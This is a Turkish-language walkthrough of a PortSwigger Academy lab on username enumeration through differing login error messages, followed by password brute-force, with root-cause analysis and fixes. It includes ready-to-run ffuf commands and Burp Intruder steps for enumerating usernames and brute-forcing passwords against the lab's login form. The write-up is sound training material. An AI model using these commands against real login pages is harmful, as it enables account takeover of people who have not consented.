---
title: "Username enumeration via different responses"
short_title: "Username enumeration"
slug: username-enumeration-different-responses
order: 3
date: 2026-10-15
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses"
category: "Authentication"
difficulty: "Apprentice"
tags: [authentication, brute-force, burp-intruder, ffuf, owasp-a07]
description: "Giriş formunun farklı hata mesajları geçerli kullanıcı adını ele veriyor; hız sınırlaması olmadığından parola da brute-force ile bulunabiliyor."
tldr:
  vuln: "Farklı hata mesajları üzerinden kullanıcı adı numaralandırma ve parola brute-force"
  impact: "Hesap ele geçirme"
  root_cause: "Ayırt edilebilir giriş yanıtları ve brute-force korumasının olmaması"
  fix: "Tek tip hata yanıtları, hız sınırlama / kilitleme ve MFA"
---

## Senaryo

Lab hem kullanıcı adı numaralandırmaya hem de parola brute-force saldırısına açık. Tahmin edilebilir bir kullanıcı adı ve parolaya sahip bir hesap var; aday kullanıcı adı ve parola listeleri lab tarafından sağlanıyor. Hedef, geçerli kullanıcı adını bulmak, parolasını kırmak ve hesap sayfasına erişmek.

## Keşif

Giriş formu kimlik bilgilerini form gövdesiyle gönderiyor:

```http
POST /login HTTP/2
Host: <lab-id>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=test&password=test
```

Rastgele bir kullanıcı adıyla dönen yanıt: `Invalid username`.

## Analiz

Hata mesajı doğrudan **kullanıcı adının** geçersiz olduğunu söylüyor. Geçerli bir kullanıcı adı yanlış parolayla gönderildiğinde mesajın farklı olması beklenir; bu fark, kullanıcı adlarını parola bilmeden doğrulamaya yarayan bir oracle sağlar.

Saldırı iki aşamalı:

1. Parola sabitken kullanıcı adlarını dene, yanıtı farklı olanı bul.
2. Kullanıcı adı sabitken parolaları dene, başarılı girişi (`302`) bul.

## İstismar

### 1. Kullanıcı adı numaralandırma

Burp Intruder'da `username` değeri payload pozisyonu olarak işaretlenir, aday kullanıcı adı listesi yüklenir ve saldırı Sniper modunda başlatılır. Sonuçlar **Length** sütununa göre sıralandığında bir istek diğerlerinden ayrışır; yanıtında `Incorrect password` yazar. Bu kullanıcı adı geçerlidir.

Aynı adım `ffuf` ile komut satırından da yapılabilir; `Invalid username` içeren yanıtlar filtrelenir:

```bash
ffuf -u https://<lab-id>.web-security-academy.net/login \
     -X POST -H "Content-Type: application/x-www-form-urlencoded" \
     -d "username=FUZZ&password=invalid" \
     -w usernames.txt -fr "Invalid username"
```

### 2. Parola brute-force

Bulunan kullanıcı adı sabitlenir, `password` pozisyonuna aday parola listesi verilir. Başarılı giriş, `/my-account` adresine yönlendiren bir `302 Found` döndürür:

```bash
ffuf -u https://<lab-id>.web-security-academy.net/login \
     -X POST -H "Content-Type: application/x-www-form-urlencoded" \
     -d "username=<kullanici>&password=FUZZ" \
     -w passwords.txt -mc 302
```

Bulunan kimlik bilgileriyle giriş yapılıp hesap sayfası açıldığında lab çözülür.

> **NOT** Burp Suite Community Edition'da Intruder hız sınırlıdır. Uzun listelerde `ffuf` ya da Turbo Intruder çok daha hızlı sonuç verir.
{: .note }

## Kök neden

İki ayrı eksik bir araya geliyor:

- **Ayırt edilebilir yanıtlar:** Uygulama "kullanıcı yok" ve "parola yanlış" durumları için farklı mesaj döndürüyor.
- **Brute-force koruması yok:** Ardışık başarısız denemelerde hız sınırlama, gecikme ya da hesap kilitleme uygulanmıyor.

## Düzeltme

- Tüm başarısız girişler için **tek tip** yanıt dönülmeli: aynı mesaj, aynı durum kodu, aynı yanıt uzunluğu ve mümkün olduğunca aynı yanıt süresi.
- Kullanıcı bulunamasa bile parola doğrulaması sahte bir hash'e karşı yapılmalı; aksi halde yanıt süresi farkı yeni bir oracle oluşturur.
- IP ve hesap bazında hız sınırlama, artan gecikme ve şüpheli girişlerde ek doğrulama uygulanmalı.
- Çok faktörlü kimlik doğrulama, parola tahmin edilse bile hesabın ele geçirilmesini engeller.

```python
# Kullanıcı yoksa da hash doğrulaması yap: zamanlama farkı oluşmasın
user = db.get_user(username)
password_ok = verify(password, user.password_hash if user else DUMMY_HASH)

if user is None or not password_ok:
    return render_login(error="Geçersiz kullanıcı adı veya parola"), 401
```

## Çıkarımlar

- Numaralandırmada farklar her zaman bu kadar belirgin değildir: tek karakterlik bir mesaj farkı, durum kodu, yanıt uzunluğu ya da yanıt süresi de bir oracle olabilir.
- Intruder sonuçlarını **Status**, **Length** ve **Response received** sütunlarına göre sıralamak farkı hızla yakalamanın yolu.
- Kimlik doğrulama zafiyetleri çoğu zaman tek bir hatadan değil, birbirini tamamlayan küçük eksiklerden doğar.
